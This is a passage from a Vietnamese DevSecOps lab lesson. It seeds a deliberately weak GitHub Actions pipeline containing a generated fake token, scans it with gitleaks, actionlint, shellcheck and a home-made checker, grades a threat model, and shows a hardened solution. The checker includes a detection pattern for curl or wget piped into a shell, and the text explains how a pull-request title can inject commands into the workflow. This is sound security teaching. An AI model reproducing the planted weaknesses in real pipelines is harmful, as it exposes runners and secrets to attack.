    impact: 3            # 1 nhẹ .. 3 rất nặng
    control: ""
    proof: ""
    owner: ""
    status: open         # open | closed | accepted</code></pre>
<p><code>01-dung-kho.mjs</code> dựng kho. Trong lúc chạy nó bịa một chuỗi giả có hình dạng token, commit, rồi “xoá” đi.</p>
<pre><code class="language-javascript">// Dựng kho LabFlow GIẢ trong tmp/dso02-labflow: đường ống cố ý yếu + một token giả đã "xoá".
import fs from 'node:fs';
import crypto from 'node:crypto';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

const here = import.meta.dirname;
const repo = path.resolve('tmp/dso02-labflow');
fs.rmSync(repo, { recursive: true, force: true });

const put = (file, text) =&gt; {
  fs.mkdirSync(path.dirname(path.join(repo, file)), { recursive: true });
  fs.writeFileSync(path.join(repo, file), text);
};
const copy = (from, to) =&gt; put(to, fs.readFileSync(path.join(here, 'khoi-dau', from), 'utf8'));
const git = (...args) =&gt; execFileSync('git', ['-c', 'user.name=Lab', '-c', 'user.email=lab@example.invalid',
  '-c', 'commit.gpgsign=false', ...args], { cwd: repo, encoding: 'utf8' });

fs.mkdirSync(repo, { recursive: true });
git('init', '-q', '-b', 'main');

copy('release.yml', '.github/workflows/release.yml');
copy('deploy.sh', 'scripts/deploy.sh');
fs.chmodSync(path.join(repo, 'scripts/deploy.sh'), 0o755);
copy('threat-model.yml', 'docs/threat-model.yml');

// Token GIẢ, ghép LÚC CHẠY: không có chuỗi giống token nào nằm sẵn trong tệp này
const abc = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
const fake = 'gh' + 'p_' + Array.from({ length: 36 }, () =&gt; abc[crypto.randomInt(abc.length)]).join('');
put('config/notify.env', &#96;NOTIFY_TOKEN=&#36;{fake}&#92;n&#96;);
git('add', '-A');
git('commit', '-q', '-m', 'init labflow pipeline');

fs.rmSync(path.join(repo, 'config/notify.env'));
git('add', '-A');
git('commit', '-q', '-m', 'remove token');

console.log('repo: tmp/dso02-labflow');
console.log('commits:', git('rev-list', '--count', 'HEAD').trim());
console.log('tracked files:');
for (const f of git('ls-files').trim().split('&#92;n')) console.log('  ' + f);</code></pre>
<pre><code class="language-bash">node 01-dung-kho.mjs</code></pre>
<div class="out">repo: tmp/dso02-labflow
commits: 2
tracked files:
  .github/workflows/release.yml
  docs/threat-model.yml
  scripts/deploy.sh</div>
<div class="callout warn"><p><strong>Cẩn thận:</strong> mỗi lần chạy <code>01-dung-kho.mjs</code> là nó xoá <code>tmp/dso02-labflow</code> rồi dựng lại, mất cả những gì bạn đã sửa trong đó. Lưu output ở <code>dso02/</code>, và chép bản sửa của bạn ra chỗ khác trước khi dựng lại.</p></div>
<h4>Đường nền: ba công cụ thật</h4>
<p><strong>Baseline</strong> (đường nền) là số đo trước khi sửa, giống cân người trước khi ăn kiêng. Không có nó thì bạn không chỉ ra được mình đã cải thiện gì.</p>
<pre><code class="language-javascript">// Đường nền (baseline): chạy BA công cụ THẬT lên kho, ghi lại trước khi sửa bất cứ gì.
import path from 'node:path';
import { spawnSync } from 'node:child_process';

const repo = path.resolve(process.argv[2] ?? 'tmp/dso02-labflow');
const run = (cmd, args) =&gt; {
  const r = spawnSync(cmd, args, { cwd: repo, encoding: 'utf8' });
  if (r.error) { console.log(&#96;&#36;{cmd}: MISSING (&#36;{r.error.code})&#96;); process.exit(2); }
  return r;
};

console.log('== gitleaks (full history)');
const g = run('gitleaks', ['git', '--redact', '--no-banner', '-l', 'error', '-f', 'json', '-r', '-', '.']);
for (const f of JSON.parse(g.stdout || '[]'))
  console.log(&#96;  &#36;{f.RuleID}  &#36;{f.File}:&#36;{f.StartLine}  commit &#36;{f.Commit.slice(0, 7)}  &#36;{f.Secret}&#96;);
console.log('exit code:', g.status);

console.log('== actionlint');
const a = run('actionlint', ['-no-color', '-oneline', '.github/workflows/release.yml']);
process.stdout.write(a.stdout);
console.log('exit code:', a.status);

console.log('== shellcheck');
const s = run('shellcheck', ['-f', 'gcc', 'scripts/deploy.sh']);
process.stdout.write(s.stdout);
console.log('exit code:', s.status);</code></pre>
<pre><code class="language-bash">node 02-soat-nen.mjs</code></pre>
<div class="out">== gitleaks (full history)
  github-pat  config/notify.env:1  commit 1ab669b  REDACTED
exit code: 1
== actionlint
.github/workflows/release.yml:18:36: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
exit code: 1
== shellcheck
scripts/deploy.sh:6:1: warning: Use 'cd ... || exit' or 'cd ... || return' in case cd fails. [SC2164]
scripts/deploy.sh:6:4: note: Double quote to prevent globbing and word splitting. [SC2086]
exit code: 1</div>
<p>Muốn giữ bản sao cho yêu cầu 1, thêm <code>&gt; baseline-tools.txt</code> sau lệnh.</p>
<p>Đọc từng phần. gitleaks đọc toàn bộ lịch sử và tìm ra token đã “xoá” (<code>REDACTED</code> nghĩa là giá trị đã bị che). actionlint chỉ nói một điều: tiêu đề pull request bị dán thẳng vào script shell, nên một cái tiêu đề có thể biến thành lệnh. ShellCheck nói <code>cd</code> có thể hỏng mà không ai biết, và một biến thiếu dấu nháy. Các dòng <code>==</code> và <code>exit code:</code> do script của ta in, không phải công cụ in.</p>
<p>Cái tiêu đề đó nguy hiểm tới đâu? Tuỳ job đang cầm gì. Tài liệu GitHub ghi: pull request từ <strong>fork</strong> (bản sao kho của người khác) không nhận secrets, và <code>GITHUB_TOKEN</code> chỉ đọc. Ngoại lệ bảo vệ đó nói về fork: nhánh nằm ngay trong cùng kho không thuộc diện ấy. Đằng nào thì lệnh bị tiêm vẫn chạy trên runner của bạn.</p>
<h4>Điều các công cụ không nói</h4>
<p>Chắc bạn đếm được nhiều hơn một chỗ trong tệp YAML. actionlint kiểm workflow viết có đúng không và cảnh báo vài biểu thức nguy hiểm; nó không phải người soát độ chắc. Vì vậy lab đưa thêm một bộ soát nhỏ tự viết, sáu quy tắc P1 đến P6, chỉ là mô phỏng để học.</p>
<table><thead><tr><th>Quy tắc</th><th>Nó tìm</th><th>Vì sao đáng lo</th></tr></thead><tbody><tr><td>P1</td><td>permissions: write-all, hoặc không khai</td><td>Token của job ghi được nhiều hơn mức cần</td></tr>
<tr><td>P2</td><td>uses: không ghim SHA 40 ký tự của commit</td><td>Tag là con trỏ, người khác dời được</td></tr>
<tr><td>P3</td><td>curl hay wget nối ống vào sh</td><td>Hôm nay máy chủ trả gì bạn chạy nấy</td></tr>
<tr><td>P4</td><td>job deploy/release/publish không có needs:</td><td>Nó không chờ test</td></tr>
<tr><td>P5</td><td>secret đặt ở env cấp workflow hoặc cấp job</td><td>Bước nào cũng đọc được, kể cả bước của người ngoài</td></tr>
<tr><td>P6</td><td>tag ảnh :latest trong script deploy</td><td>Không nói được bản nào đang chạy</td></tr></tbody></table>
<pre><code class="language-javascript">// Bộ soát TỰ VIẾT cho những điều ba công cụ trên không nói. Cần: npm install js-yaml@4.2.0
import fs from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';

const repo = path.resolve(process.argv[2] ?? 'tmp/dso02-labflow');
const read = (f) =&gt; fs.readFileSync(path.join(repo, f), 'utf8');
const wf = yaml.load(read('.github/workflows/release.yml'));
const found = [];
const add = (rule, where, why) =&gt; found.push(&#96;&#36;{rule}  &#36;{where.padEnd(18)} &#36;{why}&#96;);
const hasSecret = (env) =&gt; Object.values(env ?? {}).some((v) =&gt; String(v).includes('secrets.'));

if (wf.permissions === 'write-all') add('P1', 'workflow', 'permissions: write-all');
if (hasSecret(wf.env)) add('P5', 'workflow env', 'secret visible to EVERY step of every job');

for (const [name, job] of Object.entries(wf.jobs)) {
  if (!wf.permissions &amp;&amp; !job.permissions) add('P1', name, 'permissions not declared');
  if (job.permissions === 'write-all') add('P1', name, 'permissions: write-all');
  if (hasSecret(job.env)) add('P5', name, 'secret visible to every step of this job');
  if (/deploy|release|publish/.test(name) &amp;&amp; !job.needs) add('P4', name, 'ships without needs:');
  for (const step of job.steps ?? []) {
    const u = step.uses;
    if (u &amp;&amp; !u.startsWith('./') &amp;&amp; !/@[0-9a-f]{40}$/.test(u)) add('P2', name, &#96;not pinned to SHA: &#36;{u}&#96;);
    if (/(curl|wget)[^&#92;n|]*&#92;|&#92;s*(sudo&#92;s+)?(ba)?sh&#92;b/.test(step.run ?? '')) add('P3', name, 'downloads and runs a script');
  }
}
if (/:latest&#92;b/.test(read('scripts/deploy.sh'))) add('P6', 'scripts/deploy.sh', 'moving image tag :latest');

console.log('MÔ PHỎNG (không phải zizmor/Scorecard thật) — quy tắc theo docs.github.com "Secure use reference"');
for (const line of found) console.log(line);
console.log(&#96;findings: &#36;{found.length}&#96;);
process.exitCode = found.length ? 1 : 0;</code></pre>
<pre><code class="language-bash">node 03-soat-ong.mjs</code></pre>
<div class="out">MÔ PHỎNG (không phải zizmor/Scorecard thật) — quy tắc theo docs.github.com "Secure use reference"
P1  workflow           permissions: write-all
P5  workflow env       secret visible to EVERY step of every job
P2  test               not pinned to SHA: actions/checkout@v7
P3  test               downloads and runs a script
P4  deploy             ships without needs:
P2  deploy             not pinned to SHA: actions/checkout@v7
P6  scripts/deploy.sh  moving image tag :latest
findings: 7</div>
<p>Dòng đầu của output nói rõ đây là gì: mô phỏng, không phải zizmor hay OpenSSF Scorecard (hai công cụ thật chuyên soát workflow và kho mã). Nó chỉ giữ sáu quy tắc và bỏ qua gần hết phần còn lại. Có phát hiện thì script thoát mã 1, nên đường ống dùng được nó làm cổng chặn.</p>
<h4>Máy chấm mô hình</h4>
<pre><code class="language-javascript">// Máy chấm TỰ VIẾT cho threat-model.yml: chỉ kiểm HÌNH THỨC, không biết mô hình đúng hay sai.
import fs from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';

const repo = path.resolve(process.argv[2] ?? 'tmp/dso02-labflow');
const today = process.argv[3] ?? new Date().toISOString().slice(0, 10);
const m = yaml.load(fs.readFileSync(path.join(repo, 'docs/threat-model.yml'), 'utf8'), { schema: yaml.JSON_SCHEMA });
const errors = [];
const need = (ok, msg) =&gt; { if (!ok) errors.push(msg); };
const assets = m.assets ?? [], links = m.links ?? [], threats = m.threats ?? [];

need(assets.length &gt;= 3, &#96;assets: &#36;{assets.length}, need &gt;= 3&#96;);
need(links.length &gt;= 5, &#96;links: &#36;{links.length}, need &gt;= 5&#96;);
need(threats.length &gt;= 6, &#96;threats: &#36;{threats.length}, need &gt;= 6&#96;);
for (const l of links) {
  need(l.who_can_change?.length &gt; 0, &#96;&#36;{l.id}: who_can_change is empty&#96;);
  need(Array.isArray(l.secrets), &#96;&#36;{l.id}: secrets must be a list ([] if none)&#96;);
  need(threats.some((t) =&gt; t.link === l.id), &#96;&#36;{l.id}: no threat looks at this link&#96;);
}
for (const t of threats) {
  need(links.some((l) =&gt; l.id === t.link), &#96;&#36;{t.id}: unknown link &#36;{t.link}&#96;);
  need([1, 2, 3].includes(t.likelihood) &amp;&amp; [1, 2, 3].includes(t.impact), &#96;&#36;{t.id}: likelihood/impact must be 1..3&#96;);
  for (const k of ['what', 'control', 'proof', 'owner']) need(t[k], &#96;&#36;{t.id}: &#36;{k} is empty&#96;);
  need(['open', 'closed', 'accepted'].includes(t.status), &#96;&#36;{t.id}: bad status&#96;);
  if (t.status === 'closed') need(t.evidence &amp;&amp; fs.existsSync(path.join(repo, t.evidence)), &#96;&#36;{t.id}: closed but evidence file is missing&#96;);
  if (t.status === 'accepted') need(t.approved_by &amp;&amp; /^&#92;d{4}-&#92;d{2}-&#92;d{2}$/.test(t.expires ?? '') &amp;&amp; t.expires &gt;= today, &#96;&#36;{t.id}: accepted needs approved_by and a future expires&#96;);
}
const ranked = [...threats].sort((a, b) =&gt; b.likelihood * b.impact - a.likelihood * a.impact);
for (const t of ranked) need(t.likelihood * t.impact &lt; 6 || t.status !== 'open', &#96;&#36;{t.id}: score &gt;= 6 is still open&#96;);

console.log('score  id   link  status    what');
for (const t of ranked) console.log(&#96;&#36;{String(t.likelihood * t.impact).padStart(5)}  &#36;{t.id.padEnd(3)}  &#36;{t.link.padEnd(4)}  &#36;{t.status.padEnd(8)}  &#36;{t.what}&#96;);
for (const e of errors) console.log('x ' + e);
console.log(errors.length ? &#96;MODEL: NOT READY (&#36;{errors.length} problems)&#96; : 'MODEL: FORM OK');
process.exitCode = errors.length ? 1 : 0;</code></pre>
<p>Nhìn dòng xử lý <code>accepted</code>. Nó kiểm <em>hình dạng</em> của ngày rồi mới so sánh. Chỉ so sánh thôi thì chưa đủ: trong JavaScript, <code>String(undefined) &gt;= "2026-12-08"</code> cho ra <code>true</code>, vì chữ <code>u</code> xếp sau chữ số <code>2</code>. Ngoại lệ không ghi ngày hết hạn sẽ lọt qua.</p>
<p>Tham số cuối cố định “hôm nay”, để bạn học muộn vẫn ra đúng như trang này.</p>
<pre><code class="language-bash">node 04-cham-mo-hinh.mjs tmp/dso02-labflow 2026-12-08</code></pre>
<div class="out">score  id   link  status    what
    9  T1   L1    open      Bí mật bị commit vào lịch sử Git
x assets: 1, need &gt;= 3
x links: 1, need &gt;= 5
x threats: 1, need &gt;= 6
x T1: control is empty
x T1: proof is empty
x T1: owner is empty
x T1: score &gt;= 6 is still open
MODEL: NOT READY (7 problems)</div>
<p>Nếu bạn điền sáu dòng vô nghĩa thì sao? Máy chấm vẫn bảo hình thức ổn: nó thấy ô đã điền, không biết câu đó có đúng không. Vẫn cần người đọc soát.</p>
<p>Đỏ là đúng: khuôn mới có một mối đe doạ và chưa có gì chặn. Việc của bạn là biến nó thành <code>MODEL: FORM OK</code> với nội dung mà bạn bảo vệ được bằng miệng.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — “deploy đã needs test nên deploy an toàn”.</strong> Kho khởi đầu không có tệp test nào. Trên máy soạn, <code>node --test</code> trong thư mục rỗng báo không có test nào mà vẫn thành công:</p></div>
<div class="out">ℹ tests 0
ℹ suites 0
ℹ pass 0
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 5.20775
exit code: 0</div>
<p><code>needs:</code> chỉ có nghĩa “chờ job kia thành công”. Job không kiểm gì thì lúc nào cũng thành công.</p>
<h3>Gợi ý ba bậc</h3>
<p>Tự làm ít nhất hai mươi phút rồi mới đọc bậc 1. Đọc một bậc, đóng trang, làm tiếp, kẹt nữa mới đọc bậc sau.</p>
<h4>Bậc 1 — nhìn vào đâu</h4>
<ul><li>Với mỗi job hỏi: nếu một bước trở nên độc hại, nó đọc và ghi được gì?</li>
<li>Với mỗi dòng lấy đồ từ bên ngoài hỏi: ngày mai ai quyết nội dung của nó?</li>
<li>Với mô hình: bắt đầu từ tài sản rồi đi ngược về những người với tới được nó.</li></ul>
<h4>Bậc 2 — dùng đồ nghề nào</h4>
<ul><li><code>permissions:</code> khai ở đầu tệp, chỉ đọc; job nào thiếu quyền mà hỏng thì mới cấp thêm cho riêng job đó.</li>
<li>Chữ không tin được thì đưa vào <code>env:</code>, script đọc nó như một biến shell có dấu nháy.</li>
<li>Chuyển secret từ <code>env:</code> trên cùng xuống đúng một bước cần nó.</li>
<li>Deploy đúng commit đã test: truyền mã commit vào script.</li></ul>
<h4>Bậc 3 — gần như lời giải</h4>
<ul><li>Action <code>actions/checkout</code> v7.0.1 là commit <code>3d3c42e5aac5ba805825da76410c181273ba90b1</code>; ghi phiên bản ở chú thích bên cạnh. Tự đối chiếu trên trang phát hành của action.</li>
<li><code>deploy</code> cần <code>needs: [test]</code>, chỉ chạy khi push lên main, còn bước tải “helper” cứ xoá: không ai dùng nó.</li>
<li>Trong bash mở đầu bằng <code>set -euo pipefail</code> và bắt buộc tham số bằng <code>&#36;{1:?thông báo}</code>.</li></ul>
<h3>Rubric chấm (10 điểm)</h3>
<table><thead><tr><th>Tiêu chí</th><th>Được trọn điểm khi</th><th>Điểm</th></tr></thead><tbody><tr><td>Đường nền</td><td>Lưu output của ba công cụ và bộ soát trước khi sửa</td><td>1</td></tr>
<tr><td>Bản vẽ đường ống</td><td>Ít nhất 5 mắt xích, mỗi cái có người đổi được và bí mật</td><td>2</td></tr>
<tr><td>Mối đe doạ</td><td>Câu cụ thể, điểm giải thích được, có biện pháp, bằng chứng, người phụ trách</td><td>2</td></tr>
<tr><td>Sửa lỗi</td><td>actionlint, shellcheck, bộ soát đều im, và bạn giải thích được từng dòng đã đổi</td><td>2</td></tr>
<tr><td>Kịch bản thu hồi</td><td>Thu hồi trước; dọn lịch sử sau; nêu rõ báo cho ai</td><td>1</td></tr>
<tr><td>Canary</td><td>Ít nhất 5 lỗi cài và ghi lại các điểm mù</td><td>1</td></tr>
<tr><td>Trung thực</td><td>Thứ chưa chứng minh để open hoặc accepted có hạn, không ghi “closed”</td><td>1</td></tr></tbody></table>
<p>Đạt: từ 7 điểm. Bị điểm 0 ngay: để bí mật thật trong lab, hoặc kiểm thử hệ thống mình không được phép.</p>
<h3>🚀 Thử thách thêm</h3>
<ol><li>Mở rộng bộ soát để bắt được kiểu “tải về rồi chạy” viết thành hai lệnh. Thêm một canary chứng minh, và một lệnh tải vô hại không được phép bị báo (<strong>false positive</strong>, báo động giả: chuông cháy kêu vì khói bánh mì).</li>
<li>Quy tắc P4 tin vào tên job. Thay bằng dấu hiệu khó né hơn, ví dụ job nào đọc secret deploy hoặc khai <code>environment:</code> thì phải có <code>needs:</code>.</li>
<li>Thêm quy tắc P7 cho <code>pull_request_target</code> đi cùng checkout mã của pull request. Đọc <a href="/courses/github-actions/learn?lessonSlug=ga-14-2-bao-mat-chuoi-cung-ung">GitHub Actions 14.2</a> trước.</li>
<li>Cho bộ soát đọc mọi tệp trong <code>.github/workflows/</code> thay vì một tên cố định.</li></ol>
<h3>🛠 Mốc dự án 0: mô hình đe doạ đường ống của chính bạn</h3>
<p>Lấy đề tài bạn đã đăng ký ở <a href="/courses/devsecops/learn?lessonSlug=dso-0-8-bat-dau-tai-day">bài 0.8</a> (đề tài mẫu của khoá: “Đường ống an toàn cho LabFlow”). Mô tả đường ống bạn <em>đang thật sự có</em>, không phải cái bạn mong có. “Em chép tệp bằng tay qua SSH” là một mắt xích hợp lệ, và thường là mắt xích đáng xem.</p>
<table><thead><tr><th>Đề tài</th><th>Soi kỹ chỗ này</th></tr></thead><tbody><tr><td>LabFlow</td><td>Khoá của thiết bị IoT và khoá API trợ lý AI: nằm ở đâu trong đường ống?</td></tr>
<tr><td>API bán hàng Express + Prisma</td><td>Ai chạy được migration (đổi cấu trúc CSDL), từ máy nào</td></tr>
<tr><td>Đồ án nhóm SWP391</td><td>Ai trong nhóm đẩy được lên main; tệp .env dùng chung</td></tr>
<tr><td>Dịch vụ thư viện / đặt lịch khám Spring Boot</td><td>Plugin Maven/Gradle và tệp wrapper chạy lúc build</td></tr>
<tr><td>Backend app di động MMA301</td><td>Khoá ký app và khoá gửi thông báo đẩy</td></tr>
<tr><td>Blog trên VPS</td><td>Quyền SSH và các bước làm tay</td></tr>
<tr><td>Tự chọn</td><td>Cần có kho Git, ít nhất một phụ thuộc, và chạy được</td></tr></tbody></table>
<p>Nộp, ngay trong kho của bạn:</p>
<ul><li><code>docs/threat-model.yml</code> qua được <code>node 04-cham-mo-hinh.mjs &lt;đường dẫn kho của bạn&gt;</code>.</li>
<li><code>docs/pipeline.md</code>: các mắt xích theo thứ tự, viết chữ hoặc vẽ.</li>
<li><code>evidence/</code>: output đường nền, trong đó có lượt gitleaks chạy trên lịch sử của chính bạn (lệnh ngay dưới).</li></ul>
<pre><code class="language-bash">mkdir -p evidence
gitleaks git --redact -v --no-color . &gt; evidence/gitleaks.txt</code></pre>
<p><code>-v</code> ghi từng phát hiện (quy tắc, tệp, dòng, commit) vào tệp; thiếu nó thì tệp không cho biết tìm thấy gì, ở đâu. <code>--redact</code> che giá trị bí mật, còn <code>--no-color</code> giữ cho tệp không dính mã màu. Mã thoát 1 nghĩa là có phát hiện. Output chi tiết còn có dòng <code>Author:</code> và <code>Email:</code>: xoá chúng trước khi commit.</p>
<p>Bộ soát 03 đọc <code>.github/workflows/release.yml</code> và <code>scripts/deploy.sh</code>. Tên tệp của bạn khác thì sửa hai chuỗi đó. Chưa dùng GitHub Actions thì bỏ qua nó và tự trả lời P1–P6 bằng tay. Đọc lại tệp bằng chứng trước khi commit: không được có bí mật hay dữ liệu cá nhân.</p>
<div class="callout ok"><p><strong>Đạt khi:</strong> máy chấm in <code>MODEL: FORM OK</code>, mắt xích nào cũng có ít nhất một mối đe doạ, mối nào ghi closed đều trỏ tới tệp có thật, và bạn giải thích được mối điểm cao nhất cho bạn mình trong một phút. gitleaks mà tìm ra bí mật thật thì thu hồi nó trước mọi việc khác.</p></div>
<p>Tệp này không phải làm một lần là xong. Mỗi chương sau bịt thêm vài dòng, và <a href="/courses/devsecops/learn?lessonSlug=dso-11-1-thiet-ke">bài 11.1</a> quay lại nó khi thiết kế bản cuối.</p>
<h3>Ở công ty làm thế nào</h3>
<p>Tuần đầu làm intern DevOps, nhiều khả năng bạn được nhờ điền giúp mô hình đe doạ hơn là chủ trì nó. Mỗi đội một khác; đây là thói quen hay gặp, không phải luật.</p>
<table><thead><tr><th>Thói quen</th><th>Nghĩa là</th><th>Intern làm được gì</th></tr></thead><tbody><tr><td>Security champion</td><td>Một lập trình viên làm đầu mối bảo mật của đội</td><td>Nhờ họ soát danh sách của mình</td></tr>
<tr><td>Chặn ít, cảnh báo nhiều</td><td>Chỉ lỗi nghiêm trọng và mới phát sinh được chặn merge</td><td>Báo lỗi cũ thành danh sách có người nhận</td></tr>
<tr><td>Ngoại lệ có hạn</td><td>Người duyệt, lý do, ngày hết hạn</td><td>Không tự thêm dòng bỏ qua</td></tr>
<tr><td>Hạn vá theo mức độ (SLA)</td><td>Con số do đội hoặc khách đặt</td><td>Hỏi nó ghi ở đâu</td></tr>
<tr><td>Checklist của khách</td><td>Dự án outsourcing có thể phải đáp ứng danh sách của khách; các đợt đánh giá như ISO 27001 hay SOC 2 đòi bằng chứng</td><td>Lưu output công cụ theo từng bản phát hành</td></tr>
<tr><td>Đường ống đã siết</td><td>Quyền tối thiểu, action ghim cố định, runner dùng một lần, thông tin đăng nhập sống ngắn qua OIDC (job chứng minh danh tính thay vì cất sẵn khoá), SBOM (bảng thành phần) và chữ ký kèm bản phát hành</td><td>Học cách đọc trước khi sửa</td></tr></tbody></table>
<p>Với Jenkins, GitLab hay Azure DevOps, bốn câu hỏi y nguyên; chỉ tệp và từ ngữ đổi. Hỏi sớm: ai sửa được định nghĩa pipeline, bí mật cất ở đâu, ai cập nhật máy chủ CI?</p>
<h3>cuongthai.com: vẫn những câu hỏi đó trên một hệ thống nhỏ có thật</h3>
<p>Hiện trạng: ảnh build ở máy nhà rồi đẩy lên GHCR (kho ảnh của GitHub), VPS (máy chủ ảo thuê) kéo về và tráo container qua <code>deploy-nha.sh</code>, GitHub Actions chạy lint và kiểm kiểu cùng một job dọn đĩa hằng tuần, bí mật nằm trong tệp <code>.env</code> trên VPS. Hai chuyện có thật dưới đây trông y như dòng trong mô hình đe doạ, dù không phải bị tấn công:</p>
<table><thead><tr><th>Chuyện đã xảy ra</th><th>Câu hỏi bị trả lời muộn</th><th>Cách sửa</th></tr></thead><tbody><tr><td>03/07/2026: hai quy trình deploy tự chạy khi push lên main đua nhau, feed lỗi 500 vì schema CSDL đi sau ảnh mới; 06/07/2026 lại đua, container chết</td><td>Ai, hoặc cái gì, kích hoạt được deploy?</td><td>Bỏ deploy-khi-push; một script chạy tay, trình tự cố định</td></tr>
<tr><td>23/09/2026: script deploy đẩy HEAD lúc đẩy thay vì đúng commit đã deploy, 26 commit chưa deploy lọt lên GitHub</td><td>Thứ ta đưa đi có đúng là thứ đã kiểm?</td><td>Chốt SHA ngay lúc bắt đầu và chỉ đẩy đúng SHA đó</td></tr></tbody></table>
<div class="note-ct"><p>Chuyện thứ hai chính là lý do <code>deploy.sh</code> tham khảo bắt buộc nhận mã commit làm tham số. Dự án một người thì một trang sáu dòng, đọc lại mỗi khi đường ống đổi, là đủ. Công cụ vẽ, phương pháp bài bản và sổ theo dõi rủi ro đáng công khi nhiều người cùng có quyền deploy hoặc khách hàng đòi bằng chứng.</p></div>
<h3>Phỏng vấn viên sẽ hỏi</h3>
<h4>Intern/Fresher — “Gặp một pipeline lạ, em bắt đầu bảo mật nó thế nào?”</h4>
<ul><li><strong>Trả lời mẫu:</strong> Đọc và vẽ lại: các mắt xích, ai đổi được, bí mật ở đâu. Đo đường nền. Rồi đề xuất rủi ro cao nhất.</li>
<li><strong>Hỏi tiếp “vì sao”:</strong> Sao không cài máy quét trước? Chưa biết giữ cái gì thì không biết cảnh báo nào đáng quan tâm.</li>
<li><strong>Lỗi hay gặp:</strong> Kể năm công cụ mà không nêu được tài sản nào.</li></ul>
<h4>Intern/Fresher — “Vì sao đặt &#36;{{ github.event.pull_request.title }} trong run: là nguy hiểm?”</h4>
<ul><li><strong>Trả lời mẫu:</strong> Biểu thức được thay vào chữ của script trước khi shell đọc, mà chữ đó do người mở pull request viết.</li>
<li><strong>Hỏi tiếp “vì sao”:</strong> Sao biến môi trường giúp được? Shell nhận giá trị như dữ liệu, không phải một phần của câu lệnh.</li>
<li><strong>Lỗi hay gặp:</strong> “GitHub tự thoát ký tự rồi.”</li></ul>
<h4>1–2 năm — “Em đã ghim mọi action theo SHA. Còn lại gì?”</h4>
<ul><li><strong>Trả lời mẫu:</strong> Mã đã ghim vẫn có thể xấu, action có thể tải thêm đồ lúc chạy, và bản ghim phải được cập nhật. Còn cả quyền và bí mật theo từng bước. Trang Secure use của GitHub còn nói tới lockfile (tệp khoá phiên bản) cho action; kiểm tình trạng hiện tại của nó.</li>
<li><strong>Hỏi tiếp “vì sao”:</strong> Vậy ghim để làm gì? Tag bị dời không còn đổi được thứ bạn chạy.</li>
<li><strong>Lỗi hay gặp:</strong> Coi ghim xong là xong việc.</li></ul>
<h4>3+ năm — “Làm sao để mô hình đe doạ không mục ruỗng?”</h4>
<ul><li><strong>Trả lời mẫu:</strong> Để trong kho mã, soát khi đường ống đổi, mỗi dòng có người phụ trách và hạn, phần kiểm được thì tự động hoá.</li>
<li><strong>Hỏi tiếp “vì sao”:</strong> Sao kiểm hình thức tự động chưa đủ? Nó không biết còn thiếu mối đe doạ nào.</li>
<li><strong>Lỗi hay gặp:</strong> Một tài liệu dày viết một lần rồi không ai mở.</li></ul>
<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p>Bài của bạn khác vẫn có thể đúng. So lý do, đừng so câu chữ.</p>
<h4>Workflow</h4>
<p><code>loi-giai/release.yml</code>:</p>
<pre><code class="language-yaml">name: release
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - name: Greet
        env:
          PR_TITLE: &#36;{{ github.event.pull_request.title }}
        run: printf 'Building PR %s&#92;n' "$PR_TITLE"
      - run: node --test

  deploy:
    needs: [test]
    if: github.event_name == 'push' &amp;&amp; github.ref == 'refs/heads/main'
    runs-on: ubuntu-24.04
    environment: production
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - name: Deploy the commit that was tested
        env:
          DEPLOY_KEY: &#36;{{ secrets.DEPLOY_KEY }}
        run: ./scripts/deploy.sh "$GITHUB_SHA"</code></pre>
<table><thead><tr><th>Đổi gì</th><th>Chặn mối nào</th></tr></thead><tbody><tr><td>permissions: contents: read</td><td>Token của job chỉ đọc được mã (T3)</td></tr>
<tr><td>persist-credentials: false</td><td>checkout không để token lại trong cấu hình Git cho các bước sau (T3)</td></tr>
<tr><td>Tiêu đề PR đi qua env:</td><td>Chữ là dữ liệu, không phải lệnh (T2)</td></tr>
<tr><td>Secret chỉ ở một bước</td><td>Theo đúng tệp này, job test không nhận được nó (T3). Người sửa được tệp thì đổi được điều đó (T8)</td></tr>
<tr><td>Ghim SHA, xoá bước helper</td><td>Bớt mã bên ngoài có thể đổi (T4)</td></tr>
<tr><td>needs: [test], chỉ khi push lên main</td><td>Deploy phải chờ (T5)</td></tr>
<tr><td>environment: production</td><td>Chỗ để gắn luật phê duyệt — xem bẫy bên dưới</td></tr></tbody></table>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — viết <code>environment: production</code> KHÔNG tự sinh ra bước phê duyệt.</strong> Tài liệu GitHub ghi: tham chiếu một environment (môi trường) chưa tồn tại thì nó được tạo ra, không có luật bảo vệ hay secret nào. Bạn phải tự thêm người duyệt bắt buộc trong cài đặt kho; với gói Free, Pro và Team, người duyệt bắt buộc chỉ dùng được cho kho công khai. Chi tiết: <a href="/courses/github-actions/learn?lessonSlug=ga-9-4-moi-truong">GitHub Actions 9.4</a> và <a href="/courses/devsecops/learn?lessonSlug=dso-8-3-quyen">bài 8.3</a>.</p></div>
<h4>Script deploy</h4>
<p><code>loi-giai/deploy.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# DRY RUN: this script only prints commands, it never calls Docker
set -euo pipefail

SHA=&#36;{1:?usage: deploy.sh &lt;commit-sha&gt;}
APP_DIR=&#36;{APP_DIR:-/srv/labflow}
IMAGE="ghcr.io/example-org/labflow-api:&#36;{SHA}"

echo "cd &#36;{APP_DIR}"
echo "docker pull &#36;{IMAGE}"
echo "docker compose up -d"</code></pre>
<p>Tag đặt theo mã commit cho biết bạn muốn bản nào, nhưng tag trên registry vẫn ghi đè được. <strong>Digest</strong> (mã băm của chính nội dung ảnh) cùng chữ ký thì chắc hơn; vì vậy T6 còn để open tới chương 7.</p>
